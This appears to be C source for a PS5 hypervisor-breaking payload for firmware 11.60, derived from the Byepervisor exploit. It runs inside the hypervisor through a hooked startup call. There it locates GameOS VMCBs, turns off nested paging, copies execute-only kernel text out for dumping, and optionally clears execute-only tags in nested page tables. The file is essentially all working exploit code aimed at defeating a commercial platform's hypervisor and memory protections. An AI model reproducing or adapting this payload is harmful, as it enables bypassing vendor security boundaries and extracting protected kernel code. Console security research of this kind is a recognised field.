/*
 * Startup-AP payload for 11.60, based on the Byepervisor AP payload. The
 * hooked startup_mp call runs it inside the HV, where it turns off nested
 * paging for the GameOS VMCBs and then jumps on to the real init callback.
 */
#include "break_hv_params.h"
#include <stdint.h>

#define VMCB_IOPM_BASE_PA 0x40
#define VMCB_MSRPM_BASE_PA 0x48
#define VMCB_ASID 0x58
#define VMCB_NESTED_CTRL 0x90
#define VMCB_NESTED_CR3 0xB0
#define VMCB_CLEAN 0xC0
#define VMCB_GUEST_CR3 0x550
#define VMCB_GUEST_RIP 0x578

#define MARK_ENTERED 0x454E544552454431ULL /* "ENTERED1" */
#define MARK_DONE 0x444F4E452D415031ULL    /* "DONE-AP1" */
#define MODE_STRIKE 0x31454B4952545356ULL  /* "VSTRIKE1" */

/* Nested (NPT) page-table entry bits (AMD64 format) for the text-attribute
 * patch. param[13] carries the kernel text PHYSICAL address; 0 disables.
 * Compiled only with -DXOM_NPT_EXPERIMENT: the patch panicked the 10.40 wake
 * on 2026-11-20, so the clean-defeat build ships without it. */
#ifdef XOM_NPT_EXPERIMENT
#define NPT_P 0x1ULL
#define NPT_PS 0x80ULL
/* bit 58: Sony execute-only tag, non-architectural (ps5-hen PDE_XOTEXT). The
 * hypervisor is the only possible enforcer, and clearing this bit on the
 * NESTED tables is what ps5-hen's walk_pages_and_set_RW does to make kernel
 * text readable. The old port cleared NX(63), a bit the guest view never sets
 * on text, so it could not unblock reads. */
#define NPT_XOTEXT 0x0400000000000000ULL
#define NPT_PA_MASK 0x000ffffffffff000ULL
#define TEXT_DUMP_SIZE 0xCC0000ULL
#endif

#define read64(p) (*(volatile uint64_t *)(uintptr_t)(p))
#define read32(p) (*(volatile uint32_t *)(uintptr_t)(p))
#define write64(p, v) (*(volatile uint64_t *)(uintptr_t)(p) = (uint64_t)(v))
#define write32(p, v) (*(volatile uint32_t *)(uintptr_t)(p) = (uint32_t)(v))

static __attribute__((noinline)) void vmcb_write64(uint64_t p, uint64_t v) {
  write64(p, v);
}

/* EMC IPL probe: the same dmap reads the VMCB walk does, magic only. Kept out of
 * line so it does not cost register pressure in the VMCB scan. */
static __attribute__((noinline)) void ipl_scan(uint64_t dmap, volatile uint64_t *result) {
  uint64_t p = dmap, end = dmap + 0x1000000ULL, magic = 0, first = 0;
#pragma clang loop unroll(disable)
  for (; p != end; p += 8)
    if ((uint32_t)read64(p) == 0xD48FF9AAu) { if (!first) first = p - dmap; magic++; }
  result[16] = 0x1000000ULL >> 20;
  result[17] = magic;
  result[18] = first;
}

static void xom_copy_out(uint64_t *param, volatile uint64_t *result);
#ifdef XOM_NPT_EXPERIMENT
static void npt_patch_root(uint64_t dmap, uint64_t ncr3, uint64_t tp,
                           uint64_t te, uint64_t tlo, uint64_t thi,
                           volatile uint64_t *ext);
#endif

static __attribute__((noinline)) void vmcb_write32(uint64_t p, uint32_t v) {
  write32(p, v);
}

#ifdef XOM_NPT_EXPERIMENT
/* Clear the Sony XOTEXT tag (bit 58) on one present nested entry and return
 * that entry's PA field (flag edits never touch the PA bits). Reads need
 * neither RW nor NX changed, so neither is written: widening write permission
 * is what the 2026-11-20 run did before the wake panicked, and it is not
 * required to read. */
static uint64_t npt_clear_xo(uint64_t entry_va, uint64_t e,
                             volatile uint64_t *ext) {
  if ((e & NPT_P) && (e & NPT_XOTEXT)) {
    write64(entry_va, e & ~NPT_XOTEXT);
    ext[11]++;
  }
  return e & NPT_PA_MASK;
}

/* Clear the execute-only tag on the nested path to kernel text so it becomes
 * readable. Runs per discovered VMCB root BEFORE xom_copy_out. The tag is
 * cleared on EVERY present entry along the path (PML4/PDP/PD), as ps5-hen's
 * walk_pages_and_set_RW does, because the hypervisor may enforce it at any
 * level; at the PT level only leaves backing [tp, tp+0xCC0000) are touched.
 * Walk discipline: every TABLE page must be inside the HV region [tlo, thi);
 * anything else is counted in ext[12], never dereferenced. ext[10]=roots,
 * ext[11]=entries relaxed, ext[12]=skipped. */
static void npt_patch_root(uint64_t dmap, uint64_t ncr3, uint64_t tp,
                           uint64_t te, uint64_t tlo, uint64_t thi,
                           volatile uint64_t *ext) {
  uint64_t idx = tp >> 21, end = (te - 1) >> 21;
  ext[10]++;
  if (ncr3 < tlo || ncr3 >= thi)
    return;
  for (; idx <= end; idx++) {
    uint64_t va, e, b, l, j;
    /* PML4 entry */
    va = dmap + ncr3 + ((idx >> 18) & 511) * 8;
    e = read64(va);
    if (!(e & NPT_P)) { ext[12]++; continue; }
    b = npt_clear_xo(va, e, ext);
    if (b < tlo || b >= thi) { ext[12]++; continue; }
    /* PDP entry */
    va = dmap + b + ((idx >> 9) & 511) * 8;
    e = read64(va);
    if (!(e & NPT_P)) { ext[12]++; continue; }
    b = npt_clear_xo(va, e, ext);
    if (b < tlo || b >= thi) { ext[12]++; continue; }
    /* PD entry (2 MB level) */
    va = dmap + b + (idx & 511) * 8;
    e = read64(va);
    if (!(e & NPT_P)) { ext[12]++; continue; }
    npt_clear_xo(va, e, ext);
    if (e & NPT_PS)
      continue; /* 2 MB leaf: tag cleared above; whole page covered */
    l = e & NPT_PA_MASK;
    if (l < tlo || l >= thi) { ext[12]++; continue; }
    /* PT level (4 KB leaves): only those backing the text range */
    for (j = 0; j < 512; j++) {
      uint64_t p;
      e = read64(dmap + l + j * 8);
      if (!(e & NPT_P))
        continue;
      p = e & NPT_PA_MASK;
      if (p >= tp && p < te)
        npt_clear_xo(dmap + l + j * 8, e, ext);
    }
  }
}
#endif /* XOM_NPT_EXPERIMENT */

/* On 11.60 the HV heap and pcpus globals the legacy path reads are still zero
 * while the startup AP runs. Find this AP's VMCB by its guest CR3 and RIP, use
 * its ASID as the GameOS ASID, and write nothing unless the scan finds exactly
 * one such VMCB and sixteen valid GameOS VMCBs. */
void vmcb_disable_np(uint64_t *param) {
  /* param[3] carries the HV region base: 0x62800000 on retail/devkit,
   * the EFI-derived base on Pro (0x8E0000000). The regular bounds are
   * exactly region+0x200000 .. region+0x1000000. */
  const uint64_t hv_region = param[3] ? param[3] : 0x62800000ULL;
  /* Loader passes the contiguous mapped run (Viola unpublishes part of the
   * carveout). Older loaders leave these zero, so the defaults stay. */
  uint64_t heap_lo = hv_region + 0x200000ULL;
  uint64_t heap_hi = hv_region + 0x1000000ULL;
  if (param[8] && param[9] > param[8]) {
    heap_lo = param[8];
    heap_hi = param[9];
  }
  const uint64_t dmap = param[1];
  const uint64_t needle_rip = param[5];
  const uint64_t needle_cr3 = param[6];
  volatile uint64_t *result = (volatile uint64_t *)(uintptr_t)param[2];
  volatile uint64_t *ext = (volatile uint64_t *)(uintptr_t)param[4];
  uint64_t self_pa = 0, self_count = 0;
  uint64_t self_nctl = 0, self_ncr3 = 0, self_iopm = 0, self_msrpm = 0;
  uint64_t self_asid = 0;
  uint64_t targets = 0, self_selected = 0, written = 0, verified = 0;
  uint64_t error = 0;

  result[0] = MARK_ENTERED;
  result[1] = MODE_STRIKE;

#ifdef XOM_MINIMAL
  /* Minimal mode: enter, mark done, exit. No scans, no strike, no copy.
   * Tests the arm + wake chain + AP entry in isolation; the post-boot stale
   * report shows ENTERED1/DONE-AP1 when this path completed. */
  result[2] = MARK_DONE;
  return;
#endif

  /* NPT text-attribute patch: while scanning, relax the nested roots of
   * every GameOS VMCB when the loader passed a text PA (param[13]). Runs
   * before xom_copy_out so the AP's own text read can succeed this boot. */
#ifdef XOM_NPT_EXPERIMENT
  if (param[13]) {
    const uint64_t tab_lo = (param[3] ? param[3] : 0x62800000ULL);
    const uint64_t tab_hi = tab_lo + 0x2000000ULL;
    const uint64_t tp = param[13];
    for (uint64_t pa = heap_lo; pa < heap_hi; pa += 0x1000) {
      uint64_t p = dmap + pa, ncr3;
      if (read64(p + VMCB_NESTED_CTRL) != 9)
        continue;
      ncr3 = read64(p + VMCB_NESTED_CR3);
      if ((ncr3 & 0xfff) == 0 && ncr3 >= tab_lo && ncr3 < tab_hi)
        npt_patch_root(dmap, ncr3, tp, tp + TEXT_DUMP_SIZE, tab_lo, tab_hi,
                       ext);
    }
    ext[13] = 0x5041544EULL; /* "NTAP": patch pass ran (ext[15] is taken by
                              * the scan report at function end) */
  }
#endif /* XOM_NPT_EXPERIMENT */

  /* XOM read window first: with NPT off the guest is untranslated, so kernel
   * .text pages can be copied out for a userland dump. Kept ahead of the VMCB
   * validation so a failed check cannot suppress the dump. */
  /* scan-only rung: no text access at all, the copy-out would fault on
   * XOM-protected pages before any NPT relief. */
#if !defined(XOM_SCAN_ONLY) && !defined(XOM_STRIKE_ONLY)
  xom_copy_out(param, result);
#endif

  for (uint64_t pa = heap_lo; pa < heap_hi; pa += 0x1000) {
    uint64_t p = dmap + pa;
    /* AWAKE: needle_rip==0 selects CR3-only matching (the loader's own vCPU;
     * its saved guest RIP is whatever ran at the last VMEXIT, not stable). */
    if (read64(p + VMCB_GUEST_CR3) == needle_cr3 &&
        (needle_rip == 0 || read64(p + VMCB_GUEST_RIP) == needle_rip)) {
      if (self_count++ == 0) {
        self_pa = pa;
        self_nctl = read64(p + VMCB_NESTED_CTRL);
        self_ncr3 = read64(p + VMCB_NESTED_CR3);
        self_asid = read32(p + VMCB_ASID);
        self_iopm = read64(p + VMCB_IOPM_BASE_PA);
        self_msrpm = read64(p + VMCB_MSRPM_BASE_PA);
      }
    }
  }

  if (self_count != 1) {
    error = 1;
  } else if (self_nctl != 9 || self_asid == 0 || self_asid >= 16 ||
             (self_ncr3 & 0xfff) != 0 || self_ncr3 < heap_lo ||
             self_ncr3 >= heap_hi || (self_iopm & 0xfff) != 0 ||
             self_iopm < heap_lo || self_iopm >= heap_hi) {
    error = 2;
  }

  if (error == 0) {
    for (uint64_t pa = heap_lo; pa < heap_hi; pa += 0x1000) {
      uint64_t p = dmap + pa;
      uint64_t ncr3 = read64(p + VMCB_NESTED_CR3);
      uint64_t iopm = read64(p + VMCB_IOPM_BASE_PA);
      if (read64(p + VMCB_NESTED_CTRL) == 9 &&
          read32(p + VMCB_ASID) == self_asid && (ncr3 & 0xfff) == 0 &&
          ncr3 >= heap_lo && ncr3 < heap_hi && (iopm & 0xfff) == 0 &&
          iopm >= heap_lo && iopm < heap_hi) {
        targets++;
        if (pa == self_pa)
          self_selected = 1;
      }
    }
    if (targets != 16)
      error = 3;
    else if (!self_selected)
      error = 4;
  }

#ifdef XOM_SCAN_ONLY
  /* Bisection rung 1: scans and cardinality validation only, report to the
   * cave stash, no hypervisor write at all. */
  ext[0] = error;
  ext[1] = self_pa;
  ext[2] = self_count;
  ext[3] = targets;
  result[1] = 0x314d4e414353ULL; /* "SCANM1" */
  result[2] = MARK_DONE;
  return;
#endif
  /* No hypervisor write is reachable until all cardinality and identity
   * checks above pass. */
  if (error == 0) {
    for (uint64_t pa = heap_lo; pa < heap_hi; pa += 0x1000) {
      uint64_t p = dmap + pa;
      uint64_t nctl = read64(p + VMCB_NESTED_CTRL);
      uint64_t ncr3 = read64(p + VMCB_NESTED_CR3);
      uint64_t iopm = read64(p + VMCB_IOPM_BASE_PA);
      if (nctl == 9 && read32(p + VMCB_ASID) == self_asid &&
          (ncr3 & 0xfff) == 0 && ncr3 >= heap_lo && ncr3 < heap_hi &&
          (iopm & 0xfff) == 0 && iopm >= heap_lo && iopm < heap_hi) {
        vmcb_write64(p + VMCB_NESTED_CTRL, nctl & ~1ULL);
        vmcb_write32(p + VMCB_CLEAN, 0);
        written++;
      }
    }
    for (uint64_t pa = heap_lo; pa < heap_hi; pa += 0x1000) {
      uint64_t p = dmap + pa;
      uint64_t ncr3 = read64(p + VMCB_NESTED_CR3);
      uint64_t iopm = read64(p + VMCB_IOPM_BASE_PA);
      if (read64(p + VMCB_NESTED_CTRL) == 8 &&
          read32(p + VMCB_ASID) == self_asid && (ncr3 & 0xfff) == 0 &&
          ncr3 >= heap_lo && ncr3 < heap_hi && (iopm & 0xfff) == 0 &&
          iopm >= heap_lo && iopm < heap_hi && read32(p + VMCB_CLEAN) == 0)
        verified++;
    }
    if (written != 16 || verified != 16)
      error = 5;
  }

  ext[0] = error;
  ext[1] = self_pa;
  ext[2] = self_count;
  ext[3] = targets;
  ext[4] = self_ncr3;
  ext[5] = self_asid;
  ext[6] = self_iopm;
  ext[7] = self_msrpm;
  ext[8] = written;
  ext[9] = verified;
  result[2] = self_pa;
  result[5] = error;
  result[6] = written;
  result[7] = verified;
  result[3] = MARK_DONE;

  ipl_scan(dmap, result);

  /* Diagnostic report. Written into the cave stash (a kernel VA the loader
   * reads back after resume) because the carrier page is not writable here. */
  {
    result[4] = 0x31504552ULL; /* "REP1" */
    result[5] = error;
    result[6] = self_pa;
    result[7] = self_count;
    result[8] = targets;
    result[9] = self_ncr3;
    result[15] = written; /* asid/iopm/msrpm folded: the scan report takes 16..18 */
  }
}

/* Source and destination are PHYSICAL addresses: the AP context may not have
 * the kernel VA mapped, while the DMAP alias of every RAM page is always
 * present. Destination must be RAM (see the loader's bound check). */
static void xom_copy_out(uint64_t *param, volatile uint64_t *result) {
  uint64_t n = param[12], i;
  const volatile unsigned char *src;
  volatile unsigned char *dst;

  if (!n)
    return;
  src = (const volatile unsigned char *)(uintptr_t)(param[1] + param[10]);
  dst = (volatile unsigned char *)(uintptr_t)(param[1] + param[11]);

  /* Marker first: distinguishes "payload ran, destination ok" from
   * "destination gone" even if the source read faults. */
  dst[0] = 'C'; dst[1] = 'O'; dst[2] = 'P'; dst[3] = 'Y';
  dst[4] = '-'; dst[5] = '0'; dst[6] = '0'; dst[7] = '1';
#ifdef XOM_MARKER_ONLY
  /* Diagnostic: write markers only, no source dereference. Separates a dst
   * write fault from a text-source read fault on the wake path. COPY-000
   * (not -001): the loader's start-check must never mistake this marker for
   * a real copy and dump a stale carveout instead of arming. */
  dst[7] = '0';
  result[8] = 0x434f50592d303030ULL; /* COPY-000 */
  result[9] = 8;
  return;
#endif
  for (i = 8; i < n; i++)
    dst[i] = src[i];
  /* Tail marker: distinguishes "wrote the whole range" from "faulted halfway". */
  if (n >= 16) {
    dst[n - 8] = 'E'; dst[n - 7] = 'N'; dst[n - 6] = 'D'; dst[n - 5] = '-';
    dst[n - 4] = '0'; dst[n - 3] = '0'; dst[n - 2] = '0'; dst[n - 1] = '1';
    result[10] = 0x454e442d30303031ULL; /* END-0001 */
  }
  result[8] = 0x434f50592d303031ULL; /* COPY-001 */
  result[9] = n;
}
